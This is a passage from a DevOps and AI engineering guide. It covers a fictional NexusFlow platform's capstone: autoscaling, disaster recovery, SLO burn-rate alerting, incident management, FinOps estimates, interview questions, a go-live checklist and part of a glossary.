| **10** | Terraform IaC | `projects/phase-10-terraform-aws/` | S3 `use_lockfile=true`, AWS Provider `~>6.0`, reusable modules |
| **11** | AWS Cloud | `projects/phase-11-aws-ha-fullstack/` | VPC, S3 Gateway Endpoint, IMDSv2, IAM least-privilege, RDS Multi-AZ |
| **12** | Kubernetes & EKS | `projects/phase-12-kubernetes-eks/` | EKS `1.37`, Helm `4`, Gateway API, Karpenter, PSS `restricted` |
| **13** | GitOps & Argo CD | `projects/phase-13-gitops-argocd/` | Argo CD `v3.6.7`, `ApplicationSet`, Argo Rollouts canary |
| **14** | Observability & SRE | `projects/phase-14-observability/` | Prometheus `v3.17`, Grafana `v13.4`, Loki `v3.7`, OTel `v0.167`, SLOs |
| **15** | DevSecOps | `projects/phase-15-devsecops/` | Trivy `v0.77`, Cosign `v3.1`, Kyverno `v1.20` CEL, Vault/OpenBao + ESO |
| **16** | MLOps Training | `projects/phase-16-mlops-training/` | DVC `v3.67`, MLflow `v3.18`, Airflow `v3.4`, promotion F1 gate |
| **17** | ML Model Serving | `projects/phase-17-ml-serving/` | FastAPI serving, KServe `v0.17`, PSI drift monitor & retrain trigger |
| **18** | LLMOps | `projects/phase-18-llmops-gateway/` | `vLLM v0.35`, LiteLLM, VRAM sizing, TPM limits, model routing, USD tracking |
| **19** | RAG & AI Agents | `projects/phase-19-rag-agents/` | Qdrant `v1.20`/`pgvector 1.0`, hybrid RRF, injection guard, HITL, Langfuse `v4` |
| **20** | Enterprise Capstone | `projects/phase-20-enterprise-capstone/` | Unified blueprint, automated cross-phase verifier, DR/SLO/FinOps model |

---

<!-- SOURCE: chapters/phase_20_capstone/02_part2_reliability_slo_dr_finops.md -->

# Phase 20 (Part 2) — HA, Autoscaling, DR, Incident Ops, SLOs & FinOps

## 20.6 Reliability Engineering & Autoscaling Strategy

A single autoscaler cannot safely govern both stateless Java APIs and VRAM-bound LLM engines. NexusFlow pairs workload-specific signals with strict disruption budgets:

| Workload | Primary Scaling Signal | Scaler / Controller | Min/Max Policy & Gotchas |
| :--- | :--- | :--- | :--- |
| **Spring Boot APIs** | CPU (`65%`) + RPS / p95 latency | HPA + Karpenter (Graviton `c8g`/`m8g`) | Set `MaxRAMPercentage=75.0`, startup probe (`>=45s`), PDB `minAvailable: 66%` |
| **FastAPI AI Orchestrator** | In-flight async requests / event-loop lag | HPA (custom OTel metric) | Never scale Python async services on CPU alone when I/O-bound on LLM calls |
| **Kafka / Temporal Workers** | Consumer lag / pending workflow queue | **KEDA** ScaledObject | Scale to `minReplicaCount: 1` for critical queues; idempotent task retries mandatory |
| **vLLM `v0.35` GPU Pool** | KV-cache % utilization + waiting queue | Custom Prometheus HPA + Karpenter GPU | GPU node cold boot takes minutes: keep **1 warm replica**, avoid aggressive scale-down |
| **PostgreSQL `18` / Qdrant** | Storage IOPS, RAM cache hit ratio, connections | Vertical sizing + read replicas + PgBouncer | Connection pool **before** scaling API pods, or pod spikes exhaust `max_connections` |

**Core High-Availability Invariants:**
- **Zero single-AZ dependencies:** Spread stateless pods across 3 AZs via `topologySpreadConstraints` (`whenUnsatisfiable: DoNotSchedule` for critical tiers).
- **Graceful shutdown:** Configure `preStop` sleep (`5–10s`) + `terminationGracePeriodSeconds` (`>=45s` API, `>=120s` Temporal/streaming LLM workers) so Load Balancers drain connections before `SIGTERM` closes sockets.
- **No cascading retries:** Enforce retry budgets + exponential backoff with jitter (Phase 04) *only* at the edge or idempotent workflow step—never retry blindly across 4 microservice hops (`3^4 = 81x` amplification storm).

---

## 20.7 Disaster Recovery (DR), Backups & Game Days

Backup schedules are fiction until **automated restores succeed inside an isolated environment**. NexusFlow enforces the **3-2-1-1-0 Backup Rule** (Phase 04) with tiered DR objectives:

| Tier | Strategy | Target RPO | Target RTO | Components & Cost Trade-Off |
| :--- | :--- | :---: | :---: | :--- |
| **Tier 0 — Core Auth/Orders** | Warm Standby (Multi-Region) | `< 5 min` | `< 15 min` | RDS cross-region async replica + S3 CRR + pre-sized EKS (`min=2`) — moderate cost |
| **Tier 1 — RAG / Vector / ML** | Pilot Light + S3 Replay | `< 1 hr` | `< 1 hr` | Rebuild Qdrant indexes from immutable S3 corpus + restore MLflow artifacts from Object Lock |
| **Tier 2 — Observability / Dev** | Backup & Restore (IaC) | `< 24 hr` | `< 4 hr` | Terraform `apply` + Velero cluster state + Prometheus remote-write snapshots — lowest cost |

> [!WARNING]
> **Immutable Ransomware Protection:** Store production PostgreSQL base backups, WAL archives, Terraform state versions, and ML model artifacts in **S3 buckets with Versioning + Object Lock (Compliance Mode)** and a separate break-glass AWS backup account—never let a compromised EKS node role delete backups!

**Quarterly DR Game Day Checklist:**
1. Restore last night's encrypted PostgreSQL 18 backup into an isolated VPC; verify row counts, checksums, and `pgvector` index health.
2. Simulate primary AZ blackhole (`network ACL` deny in staging); confirm RDS Multi-AZ failover `< 60s` and pod rescheduling.
3. Re-provision one EKS namespace from scratch purely via **Argo CD `v3.6.7`** + **ESO/OpenBao** to catch hidden manual `kubectl edit` drift.
4. Record *measured* RPO/RTO against targets; publish remediation tickets for any gap `> 10%`.

---

## 20.8 SLO Implementation & Multi-Window Burn-Rate Alerting

Alerting on raw CPU spikes creates alert fatigue; alerting on **SLO error-budget burn rate** pages humans *only* when user experience is genuinely at risk:

| Service / User Journey | SLI Definition | 30-Day SLO Target | Error Budget (Minutes) |
| :--- | :--- | :---: | :---: |
| **Order/Billing REST API** | Good (`2xx/3xx/4xx != 429`, `< 500ms`) / Total | `99.95%` | `21.6 min / 30d` |
| **ML Inference Endpoint** | Non-`5xx` predictions `< 150ms` p95 | `99.9%` | `43.2 min / 30d` |
| **LLM Gateway (Interactive)** | `TTFT < 1.5s` & successful completion | `99.5%` | `216 min / 30d` |
| **Agent Workflows (Async)** | Completed or cleanly `AWAITING_APPROVAL` within SLA | `99.0%` | `432 min / 30d` |

```promql
# Example multi-window, multi-burn-rate alert (Google SRE Workbook pattern)
# Page SEV-1 when 1h AND 5m error rates both exceed 14.4x the 99.95% budget (0.0005)
(
  sum(rate(http_requests_total{service="order-service",status=~"5.."}[1h]))
  /
  sum(rate(http_requests_total{service="order-service"}[1h]))
) > (14.4 * 0.0005)
and
(
  sum(rate(http_requests_total{service="order-service",status=~"5.."}[5m]))
  /
  sum(rate(http_requests_total{service="order-service"}[5m]))
) > (14.4 * 0.0005)
```

**Error-Budget Governance Policy:**
- **Budget remaining `> 25%`:** Normal feature velocity and automated canary promotions.
- **Budget remaining `1%–25%`:** Freeze risky schema/infra migrations; prioritize top-3 reliability debt items.
- **Budget exhausted (`0%`):** Halt non-security feature launches; require VP/Principal sign-off and reliability sprint until rolling budget recovers.

---

## 20.9 Incident Management (SEV-1 to SEV-4) & Postmortems

| Severity | Definition | Response SLA | Comms Cadence | Escalation |
| :--- | :--- | :---: | :--- | :--- |
| **SEV-1** | Total outage, data loss, active breach, or cross-tenant RAG leak | `< 5 min` (24×7 page) | Every `15 min` | Incident Commander + Security + Exec |
| **SEV-2** | Major degradation (SLO burn `> 6x`, LLM gateway down with fallback failing) | `< 15 min` | Every `30 min` | On-call SRE + Service Lead |
| **SEV-3** | Minor feature broken, single non-prod env or batch Airflow DAG delayed | Next business hour | Daily | Owning team channel |
| **SEV-4** | Cosmetic bug, non-urgent doc/alert tuning | Sprint backlog | Weekly | Ticket queue |

**Blameless Postmortem Template (published within 48 hours of SEV-1/2):**
1. **Impact Summary:** Exact UTC window, affected tenants, revenue/SLA impact, error budget consumed.
2. **Timeline:** Timestamped UTC detection → triage → mitigation → recovery events (pulled from Grafana/Loki/Langfuse trace IDs, never memory).
3. **Root Cause & Contributing Factors:** Technical *and* process/guardrail gaps (avoid "human error" as a root cause!).
4. **What Worked Well / Where We Got Lucky:** Preserve positive resilience patterns.
5. **Preventive Action Items:** Owner + due date + verification test (e.g., Kyverno rule, PromQL alert, unit test in CI).

---

## 20.10 Enterprise FinOps & AI Cost Optimization

Cloud bills for modern AI platforms fail in **four predictable places**: idle GPU instances, unconstrained NAT Gateway egress, un-routed frontier LLM token spend, and un-lifecycle'd logs/object storage.

### Reference Monthly Baseline Budget (Illustrative Mid-Scale Production)

> [!NOTE]
> The figures below are **illustrative planning estimates** (us-east-1 list/blended assumptions, NOT live AWS quotes). Always confirm exact current pricing via AWS Pricing Calculator and Cost Explorer/CUR before budgeting.

| Cost Category | Unoptimized Baseline | Optimized NexusFlow Design | Primary Lever | Est. Monthly Savings |
| :--- | ---: | ---: | :--- | ---: |
| **Compute (EKS Apps)** | `$3,200` | `$1,950` | Graviton (`m8g`), Karpenter consolidation, Spot workers | `39%` |
| **Data (RDS PG18 + Redis + S3)** | `$2,100` | `$1,580` | GP3 right-sizing, S3 Intelligent-Tiering & lifecycle expiry | `25%` |
| **Networking (NAT + Egress)** | `$950` | `$320` | **S3 Gateway Endpoint** (free!), VPC interface endpoints selectively | `66%` |
| **GPU Inference (`vLLM`)** | `$6,400` | `$3,840` | FP8 quantization (halves VRAM!), continuous batching, off-peak scale | `40%` |
| **Hosted LLM Tokens** | `$5,800` | `$2,320` | LiteLLM tiered routing (small/local first), semantic cache, prompt caps | `60%` |
| **Observability (Logs/Metrics)** | `$1,550` | `$890` | Loki label discipline, drop high-cardinality pod UID labels, sampling | `43%` |
| **Total Monthly Estimate** | **`$20,000`** | **`$10,900`** | **Full-stack engineering FinOps** | **`~$9,100 / mo (45.5%)`** |

**Non-Negotiable FinOps Guardrails:**
- Tag every cloud resource (`env`, `service`, `team`, `cost-center`, `data-class`) via Terraform `default_tags` (Phase 10).
- Enforce per-tenant **TPM/USD daily budget caps** inside **LiteLLM** (Phase 18) and `max_steps` inside agent orchestrators (Phase 19).
- Set **AWS Budgets anomaly alerts** at `80%`, `100%`, and `120%` forecasted spend with Slack/PagerDuty hooks.
- Review **idle GPUs (`DCGM_FI_DEV_GPU_UTIL < 15%`)**, orphaned EBS volumes, and unused ALB/EIPs weekly.

---

<!-- SOURCE: chapters/phase_20_capstone/03_part3_capstone_project_and_interviews.md -->

# Phase 20 (Part 3) — Capstone Project 20, Exercises & Principal Interviews

## 20.11 Project 20: NexusFlow Enterprise AI Platform Capstone

### 1–5. Business Scenario, Problem, Objectives, Functional & Non-Functional Requirements
- **Scenario:** NexusFlow is scaling from a single-team SaaS prototype to a multi-tenant regulated enterprise platform running **billing/order microservices** alongside **fraud ML scoring, internal policy RAG, and autonomous support/ops agents**.
- **Problem:** Siloed pipelines, unverified container images, inconsistent IAM permissions, invisible agent tool loops, unmonitored model drift, and runaway GPU/token spend expose the company to outages, breaches, and margin erosion.
- **Objectives:** Unify Phases 01–19 under one declarative platform blueprint with automated invariant verification, DR/SLO contracts, incident runbooks, and transparent FinOps modeling.
- **Functional Requirements:** Serve REST APIs, ML inference, hybrid RRF RAG with tenant ACLs, and approval-gated durable agent workflows via a single TLS 1.3 gateway; deploy continuously via GitOps with canary rollbacks.
- **Non-Functional Requirements:** `99.95%` core API availability; `< 5 min` Tier-0 RPO / `< 15 min` RTO; zero static cloud keys; zero cross-tenant RAG leakage; full OpenTelemetry + Langfuse trace correlation; reproducible automated offline verification.

### 6–10. Technology Selection, Architecture & Complete Folder Structure
All component selections align with the verified December 2026 baselines in Section 20.1 (`Java 25 / Spring Boot 4.2.1`, `FastAPI 0.168.x`, `PG 18`, `Redis 8.2`, `Kafka 4.2 KRaft`, `Qdrant v1.20.4`, `pgvector v1.0.0`, `MLflow v3.18.2`, `KServe v0.17`, `vLLM v0.35.0`, `LiteLLM`, `LangGraph 1.3.6`, `Spring AI 2.1.1`, `Temporal v1.33.0`, `Langfuse v4`, `Terraform >=1.10`, `AWS Provider ~>6.0`, `EKS 1.37`, `Helm 4`, `Argo CD v3.6.7`, `Prometheus v3.17.0`, `Grafana v13.4.1`, `Loki v3.7.11`, `OTel v0.167.0`, `Trivy v0.77.0`, `Cosign v3.1.7`, `Kyverno v1.20.0`, `Vault v2.2.3`/`OpenBao v2.7.4`).

```text
projects/phase-20-enterprise-capstone/
├── README.md
├── config/
│   └── platform-blueprint.json        # Declarative 7-layer NexusFlow manifest (all 20 phases)
├── runbooks/
│   └── sev1-incident-runbook.md       # 03:00 triage, rollback & postmortem runbook
├── src/
│   └── capstone_verifier.py           # Cross-phase repo, invariant, SLO, DR & FinOps verifier
└── tests/
    └── test_capstone.py               # Automated offline verification suite
```

### 11–16. Installation, Execution, Testing & Validation
Zero external dependencies are required to run the capstone verifier locally (Python 3.12+ standard library):

```bash
# Run full automated capstone verification suite
python -m unittest discover -s projects/phase-20-enterprise-capstone/tests -v

# Print human-readable enterprise readiness, SLO error-budget & FinOps report
python projects/phase-20-enterprise-capstone/src/capstone_verifier.py
```

What `capstone_verifier.py` checks **directly against this repository on disk**:
1. Confirms all **20 companion projects** (`projects/phase-01-*` through `projects/phase-20-*`) exist on disk.
2. Confirms all **7 architecture layers** and mandatory December 2026 standards (no retired `ingress-nginx`, no DynamoDB TF lock, no archived `TorchServe` as active server, `use_lockfile`, PG18, Kafka KRaft, Gateway API, Cosign, Kyverno CEL, Langfuse, Temporal, HITL) are declared in `config/platform-blueprint.json`.
3. Computes exact **30-day SLO error budgets** (minutes) and **burn-rate alert thresholds** (`14.4×` 1h/5m fast page; `6×` 6h/30m ticket).
4. Computes **FinOps delta** (unoptimized vs. optimized monthly total and percentage savings) and checks DR **RPO/RTO** tier compliance (`Tier 0` RPO `<= 5m`, RTO `<= 15m`).

### 17–22. Failure Simulation, Troubleshooting, Security, Performance & Cost Notes
- **Failure Simulation:** Test `capstone_verifier.py` with a mutated blueprint missing `tenant_acl_filter` or using `ingress-nginx` → verifier fails with explicit error list (`test_mutated_blueprint_fails_invariants`).
- **Live Cloud Simulation (AWS staging only — NOT executed offline here):** Run `terraform validate`, `aws iam validate-policy` (Access Analyzer), `helm lint`, `kyverno test`, Trivy image scan, Cosign verify, `k6` load test, and Chaos Mesh pod-kill/AZ-isolation drills before production launch.
- **Security Controls:** Zero static credentials (`OIDC` + `EKS Pod Identity` + `OpenBao/Vault` + `ESO`), `PSS restricted`, Kyverno CEL signature enforcement, IMDSv2, encrypted EBS/RDS/S3 + Object Lock, tenant ACLs before vector scoring, indirect prompt-injection filtering, HITL approval gates.
- **Production Deployment Sequence:**
  1. Provision VPC/IAM/KMS/RDS/S3/EKS via **Terraform `>=1.10`** (`use_lockfile=true`).
  2. Bootstrap **Argo CD `v3.6.7`**, **Kyverno `v1.20.0`**, **OpenBao/Vault + ESO**, **OTel/Prometheus/Grafana/Loki/Langfuse**, **Karpenter**, and **Gateway API**.
  3. Apply Ansible baseline if operating any supporting Linux VMs/bastions.
  4. Merge signed application/AI Helm values into the GitOps repo; Argo Rollouts shifts canary traffic (`5% → 25% → 50% → 100%`) gated on PromQL error-budget metrics.
  5. Execute smoke tests, DR restore verification, and SLO dashboard sign-off.

### 23. Final Deliverables Checklist
- [x] Consolidated master Markdown (`book/master/Modern_DevOps_Software_AI_Engineering_Master.md`) covering Phases 01–20.
- [x] Clickable Table of Contents & Index (`book/master/TOC_AND_INDEX.md`).
- [x] Progressive Glossary (`book/appendices/01_glossary.md`) and Official References (`book/appendices/02_references.md`).
- [x] 20 executable companion project directories (`projects/phase-01-*` through `projects/phase-20-*`).
- [x] **One single consolidated PDF:** `Modern_DevOps_Software_AI_Engineering_Complete_Guide.pdf`.

---

## 20.12 Capstone Hands-On Exercises
1. **Run the Capstone Verifier:** Execute `capstone_verifier.py` and `test_capstone.py`; inspect every SLO error budget and FinOps line item.
2. **Add a New Microservice:** Register a `notification-service` in `config/platform-blueprint.json` with an explicit SLO target, owner, and DR tier; confirm verification stays green.
3. **Simulate a Governance Regression:** Temporarily flip `"enforce_cosign_verify": false` and confirm the verifier blocks readiness.
4. **Live Sandbox Extension:** Spin up a local Kind/k3d cluster, install Gateway API + Prometheus + Argo CD, and deploy the Phase 12/13 manifests to practice a real rollback.
5. **Run a Tabletop SEV-1 Drill:** Walk your team through `projects/phase-20-enterprise-capstone/runbooks/sev1-incident-runbook.md` for a simulated cross-tenant RAG leak or `vLLM` KV-cache OOM outage.

---

## 20.13 Principal-Level System Design & Interview Q&A

1. **Design an end-to-end delivery pipeline for both Spring Boot microservices and LLM/agent services without duplicating security controls.**  
   Use shared reusable workflows (OIDC STS, Trivy, CycloneDX SBOM, Cosign keyless signing), converging on GitOps (`Argo CD v3.6.7`) and cluster-level **Kyverno `v1.20.0`** CEL verification. Divergence occurs strictly at the validation layer: Java runs JUnit 6 + Testcontainers + JaCoCo; ML runs DVC/MLflow F1 promotion gates; RAG/agents run recall, faithfulness, and indirect prompt-injection red-team evals before promoting Git tags.

2. **How do you prevent a bad agent deployment from burning `$50,000` overnight or deleting customer data?**  
   Defense in depth across 4 layers: (1) **LiteLLM** per-tenant/per-service hard TPM and daily USD budget caps; (2) agent orchestrator `max_steps` + wall-clock timeouts; (3) least-privilege tool separation + **HITL approval gates** (`Temporal v1.33` durable pauses) on destructive writes; (4) **Langfuse `v4`** + Prometheus cost-burn-rate alerts triggering circuit-breaker kill switches.

3. **Why did Kubernetes teams migrate away from `ingress-nginx` and Terraform teams away from DynamoDB state locking?**  
   `kubernetes/ingress-nginx` was **retired in March 2026**, making **Gateway API** (`Gateway`/`HTTPRoute`) the standard for expressive, multi-team, role-oriented routing (canary weights, headers, gRPC, TLS). Terraform `>=1.10` / OpenTofu added native S3 conditional-write locking (`use_lockfile = true`), eliminating DynamoDB table sprawl, IAM surface, and extra cost.

4. **Your p99 latency on the AI assistant jumped from `1.2s` to `14s`, yet CPU is `28%`. Walk through your triage.**  
   Use OpenTelemetry + Langfuse trace spans (`traceparent`) to isolate the slow child span: check (a) **Qdrant/pgvector** filtered search time (missing HNSW/payload index?); (b) **`vLLM` waiting queue & KV-cache saturation** (GPU VRAM pressure causes preemption spikes even when host CPU sits idle); (c) **TTFT vs TPOT** split (long RAG prompts inflate prefill TTFT); (d) external **LiteLLM** upstream `429` retries / backoff amplification.

5. **How do you achieve `RPO < 5 min` and `RTO < 15 min` for an enterprise AI SaaS without paying `2x` full idle GPU cost?**  
   Keep **Tier-0 transactional state** (RDS PG18 cross-region replica, S3 CRR, minimal EKS API nodes) in warm standby while relying on **re-creatable/routed AI capacity**: fail over LLM inference temporarily to a hosted API fallback via **LiteLLM** during regional GPU re-provisioning, and rebuild stateless Qdrant indexes from immutable Object-Lock S3 snapshots while keeping the core order/billing path unaffected.

6. **How do classical ML drift monitoring and LLM/agent observability complement each other?**  
   Classical ML monitors statistical input/prediction shift (**PSI/KS**) and delayed label accuracy (Phase 17). LLMs/agents rarely have simple numeric labels, so **Langfuse `v4`** pairs trace-level operational metrics (`TTFT`, `TPOT`, tokens, USD, tool failure rate) with continuous **automated evaluators** (hallucination/faithfulness, citation accuracy, guardrail trigger rate, user thumbs-down) and periodic human review.

7. **Explain why `tenant_id` filtering must happen inside the vector DB query rather than after LLM generation or prompt assembly.**  
   Post-filtering wastes top-K recall, leaks unauthorized documents into the LLM context window (risking extraction via prompt injection), and violates SOC 2/GDPR data-boundary isolation. Filtering *at retrieval time* guarantees unauthorized vectors never leave storage.

8. **What distinguishes a mature SRE error-budget policy from a vanity uptime dashboard?**  
   A dashboard is passive; an **error-budget policy** ties objective burn-rate alerts (`14.4×` fast burn / `6×` slow burn) directly to **change-management decisions**—pausing non-security launches and shifting engineering capacity to reliability debt when burn accelerates.

9. **How do you cut an AWS + AI bill by `35–50%` without harming reliability?**  
   Eliminate pure waste first: **S3 Gateway Endpoints** (remove NAT per-GB fees), right-sized Graviton + Karpenter Spot for fault-tolerant workers, **FP8 quantization + continuous batching** on `vLLM`, **LiteLLM tiered routing** (send simple queries to small/local models + semantic cache), Loki label cardinality pruning, and S3 Intelligent-Tiering/lifecycle expiry.

10. **You inherited a 5-year-old Jenkins + EC2 fleet and must modernize to EKS + GitOps + AI safely. What is your 90-day phased roadmap?**  
    *Days 1–30:* Establish baselines, observability (OTel/Prometheus/Loki), SBOM/Trivy visibility, Terraform remote state (`use_lockfile`), and stop secret sprawl (Vault/OpenBao + Push Protection).  
    *Days 31–60:* Containerize top 2 services (multi-stage non-root), stand up EKS `1.37` + Gateway API + Argo CD `v3.6` + Kyverno `v1.20` (`Audit` mode first), migrate CI secrets to OIDC.  
    *Days 61–90:* Switch Kyverno to `Enforce` on new workloads, enable Argo Rollouts canary + SLO alerts, onboard FastAPI/RAG/LLM gateway with hard budget caps, and run the first DR restore game day.

---

<!-- SOURCE: chapters/phase_20_capstone/04_phase20_final_summary_and_signoff.md -->

# Phase 20 (Part 4) — Final Summary, Mastery Checklist & Release Sign-Off

## Final 20-Phase Completion Summary

With **Phase 20** integrated, all **20 sequential phases** of ***Modern DevOps Engineering: Complete Industry-Level Guide for Software Developers and AI Engineers*** are complete and consolidated into a single reference manual spanning foundational Linux administration through enterprise multi-agent AI operations.

## Role-Based Mastery Takeaways

| Engineering Role | Highest-Leverage Phases | Core Production Outcomes Achieved |
| :--- | :--- | :--- |
| **Software Developer** | P02, P03, P06, P07, P09, P14, P19 | Ship secure, tested, observable Java 25/Spring Boot 4.2 & Python/FastAPI services with clean Git governance and Spring AI/RAG integration. |
| **DevOps / Platform Engineer** | P01, P04, P05, P07–P13, P15 | Deliver self-service Terraform `>=1.10`, EKS `1.37`, Helm `4`, Argo CD `v3.6`, Kyverno `v1.20`, OpenBao/Vault, and zero-static-key CI/CD platforms. |
| **Site Reliability Engineer (SRE)** | P01, P02, P11, P12, P14, P20 | Operate Multi-AZ HA topologies, SLO multi-window burn-rate alerts, 3-2-1-1-0 backups, DR game days, blameless postmortems, and FinOps guardrails. |
| **AI / ML / Agent Engineer** | P04, P09, P14, P16–P20 | Industrialize DVC/MLflow pipelines, drift-monitored serving, `vLLM` GPU clusters, LiteLLM routing/budgets, hybrid RRF RAG, Temporal agents, and Langfuse `v4` tracing. |

## Production Go-Live Readiness Gate (20-Point Sign-Off)

1. Non-root processes, least-privilege `sudoers`, hardened OpenSSH, and read-only container filesystems enabled.
2. TLS 1.3 enforced end-to-end; SSE streams configured with buffering disabled; `ingress-nginx` replaced by Gateway API.
3. GitHub Rulesets, Push Protection, Conventional Commits, and SHA-pinned Actions active.
4. Automated backups follow 3-2-1-1-0 with S3 Object Lock and verified isolated restores.
5. Infrastructure managed declaratively in Terraform `>=1.10` / OpenTofu with S3 `use_lockfile = true`.
6. Zero static AWS access keys in CI/CD or pods (OIDC federation + EKS Pod Identity).
7. IAM policies validated via AWS IAM Access Analyzer (`validate-policy`) before production apply *(manual cloud step)*.
8. Kubernetes workloads meet Pod Security Standards (`restricted`) with explicit CPU/memory requests & limits.
9. Deployments reconciled exclusively via Argo CD `v3.6.7` GitOps with canary metric-driven rollback.
10. Images carry Trivy-scanned CycloneDX/SPDX SBOMs and Cosign `v3.1.7` signatures verified by Kyverno `v1.20.0`.
11. Secrets injected dynamically from Vault `v2.2.3` / OpenBao `v2.7.4` via External Secrets Operator.
12. Unified OTel `v0.167.0` pipeline exports metrics (Prometheus `v3.17`), logs (Loki `v3.7` / OpenSearch), traces, and AI spans (Langfuse `v4`).
13. SLOs defined with multi-window burn-rate alerting and documented error-budget freeze rules.
14. ML training tracks dataset hashes (DVC), runs (MLflow `v3.18`), and automated F1 promotion gates (`@champion`).
15. Online ML serving emits PSI drift metrics triggering automated retraining pipelines.
16. LLM gateway (`LiteLLM` + `vLLM v0.35`) enforces TPM rate limits, tiered routing, and daily USD budget caps.
17. RAG queries enforce `tenant_id` ACL filters *inside* the vector DB query prior to ranking/synthesis.
18. Agent orchestrators block indirect prompt injections, cap `max_steps`, checkpoint durably (Temporal `v1.33`), and enforce HITL gates for destructive actions.
19. Incident runbooks (SEV-1..4), escalation rotations, and 48-hour blameless postmortem templates are rehearsed quarterly.
20. Resource tagging, S3 Gateway Endpoints, Spot/Graviton sizing, GPU utilization monitoring, and AWS Budgets anomaly alerts are active.

## Honest Scope & Local Verification Disclaimer

Across all 20 phases, companion scripts, Java compiles, Git hooks, Python services, validators, and unit tests were executed locally where tooling permitted (Windows 11, Python 3.12.10, GNU bash 5.3.20, JDK 21.0.12.1, Maven 3.9.16, Git 2.56.1). Cloud-live operations—including live AWS IAM Access Analyzer `validate-policy` runs, production Terraform applies, EKS/Argo CD/Kyverno cluster syncs, Docker daemon builds, live GPU `vLLM` clusters, and live Qdrant/Temporal/Langfuse servers—are clearly documented for execution in your target Linux/cloud environment before production cutover.

---

**Congratulations on completing all 20 phases of the NexusFlow Enterprise DevOps & AI Engineering Guide!**

---

<!-- SOURCE: appendices/01_glossary.md -->

# Appendix A — Glossary of Terms

*(Complete glossary covering Front Matter through Phase 20 — all 20 phases consolidated.)*

| Term | Definition | Phase |
| :--- | :--- | :---: |
| **AppArmor** | Path-based Linux Security Module (LSM) providing Mandatory Access Control (MAC) on Ubuntu and Debian. | 01 |
| **cgroups v2** | Unified Linux kernel resource-control hierarchy (`/sys/fs/cgroup`) enforcing CPU, memory, I/O, PID limits, and Pressure Stall Information (PSI). | 01 |
| **Chrony** | NTP/NTS time-synchronization daemon; default on Ubuntu 26.04 LTS (replacing `systemd-timesyncd`) and RHEL. | 01 |
| **DAC (Discretionary Access Control)** | Standard POSIX owner/group/other (`rwx`) permission model controlled by resource owners. | 01 |
| **D-State (Uninterruptible Sleep)** | Process state blocked in kernel I/O; contributes to Linux load average and cannot be terminated by `SIGKILL` until I/O resolves. | 01 |
| **Ed25519** | Modern, fast, side-channel-resistant elliptic-curve SSH signature algorithm replacing RSA-2048 and removed DSA. | 01 |
| **EEVDF** | *Earliest Eligible Virtual Deadline First* CPU scheduler that replaced CFS as the Linux default `SCHED_NORMAL` scheduler in kernel 6.6. | 01 |
| **FHS (Filesystem Hierarchy Standard)** | Convention defining Linux directory roles (`/etc`, `/var`, `/opt`, `/usr`, `/run`, etc.). Modern distros merge `/bin`, `/sbin`, and `/lib` into `/usr/*`. | 01 |
| **Hard Link** | Additional directory entry pointing to the same inode number within a single filesystem. | 01 |
| **Inode** | Kernel filesystem metadata record storing permissions, ownership, timestamps, link count, size, and block pointers (excluding filename). | 01 |
| **Inode Exhaustion** | Outage where millions of tiny files consume 100% of filesystem inodes (`df -i`), causing `No space left on device` even with free bytes remaining. | 01 |
| **LSM (Linux Security Module)** | Kernel hook framework supporting Mandatory Access Control engines like SELinux and AppArmor. | 01 |
| **LVM (Logical Volume Manager)** | Abstraction stacking Physical Volumes (PV) → Volume Groups (VG) → Logical Volumes (LV) enabling online storage expansion and snapshots. | 01 |
| **`mlkem768x25519-sha256`** | Hybrid post-quantum key exchange algorithm enabled by default in OpenSSH 10.0+ (combining ML-KEM-768 with X25519). | 01 |
| **Namespaces** | Kernel isolation primitives (`pid`, `net`, `mnt`, `ipc`, `uts`, `user`, `cgroup`, `time`) scoping what a process can observe. | 01 |
| **NTS (Network Time Security)** | Cryptographically authenticated extension to NTP preventing clock-spoofing attacks. | 01 |
| **OOM Killer** | Kernel mechanism terminating processes (`SIGKILL`, exit `137`) when host or cgroup v2 memory (+ swap) is exhausted. | 01 |
| **Page Cache** | Reclaimable RAM buffer caching disk file contents to accelerate reads and writes. | 01 |
| **PID 1** | First user-space process launched by the kernel (typically `systemd` on server VMs); starts services and reaps orphan processes. | 01 |
| **PSI (Pressure Stall Information)** | Kernel telemetry (`/proc/pressure/{cpu,memory,io}`) quantifying time tasks wait on contended resources. | 01 |
| **PTY / TTY** | Pseudo-terminal / teletype device mediating terminal line discipline, signals, and interactive sessions. | 01 |
| **`sched_ext`** | Linux 6.12+ extensible scheduler class allowing custom BPF CPU schedulers with EEVDF as safe fallback. | 01 |
| **SELinux** | Label/type-based Linux Security Module enforcing Mandatory Access Control on RHEL, Rocky, Alma, and Fedora. | 01 |
| **SGID / SUID / Sticky** | Special POSIX bits: `2000` (group inheritance/EGID), `4000` (run as owner EUID), `1000` (restrict deletion in shared dirs like `/tmp`). | 01 |
| **`ssh.socket`** | `systemd` socket-activation unit managing OpenSSH port binding by default on Ubuntu 24.04/26.04 LTS. | 01 |
| **`sshd-auth` / `sshd-session`** | Privilege-separated OpenSSH binaries (`sshd-session` in 9.8+, `sshd-auth` in 10.0+) isolating pre-auth parsing from authenticated sessions. | 01 |
| **Symbolic Link (Symlink)** | Special file storing a pathname pointer to another file or directory across filesystems. | 01 |
| **USE Method** | Troubleshooting framework inspecting **U**tilization, **S**aturation, and **E**rrors for every system resource. | 01 |
| **Zombie Process (`Z`)** | Terminated process retaining a PID table entry until its parent reads its exit status via `wait()`. | 01 |
| **ALPN** | Application-Layer Protocol Negotiation TLS extension selecting `h2` vs `http/1.1` during handshake with zero extra round-trip. | 02 |
| **ARP / NDP** | Protocols resolving IPv4 (ARP broadcast) and IPv6 (NDP ICMPv6 multicast) addresses to L2 MAC addresses on a local link. | 02 |
| **CIDR** | Classless Inter-Domain Routing (`A.B.C.D/N`), specifying network prefix length and host address pool size (`2^(32-N)`). | 02 |
| **`conntrack`** | Linux kernel connection-tracking table powering stateful firewalls (`nftables`) and NAT translation. | 02 |
| **DORA** | Four-step DHCP lease exchange: **D**iscover, **O**ffer, **R**equest, **A**cknowledge. | 02 |
| **`epoll`** | Linux O(1) I/O readiness notification API allowing event-driven servers like Nginx to handle massive concurrency on few workers. | 02 |
| **HTTP/3 (QUIC)** | HTTP over encrypted UDP streams with built-in TLS 1.3, eliminating TCP head-of-line blocking on lossy networks. | 02 |
| **mTLS (Mutual TLS)** | TLS where both server and client present and verify X.509 certificates for strong bidirectional identity. | 02 |
| **NAT (SNAT/DNAT/PAT)** | Rewriting source/destination IPs and ports across private/public boundaries via `conntrack`. | 02 |
| **`nftables`** | Unified modern Linux packet-filtering framework replacing legacy `iptables`/`ip6tables`/`arptables`/`ebtables`. | 02 |
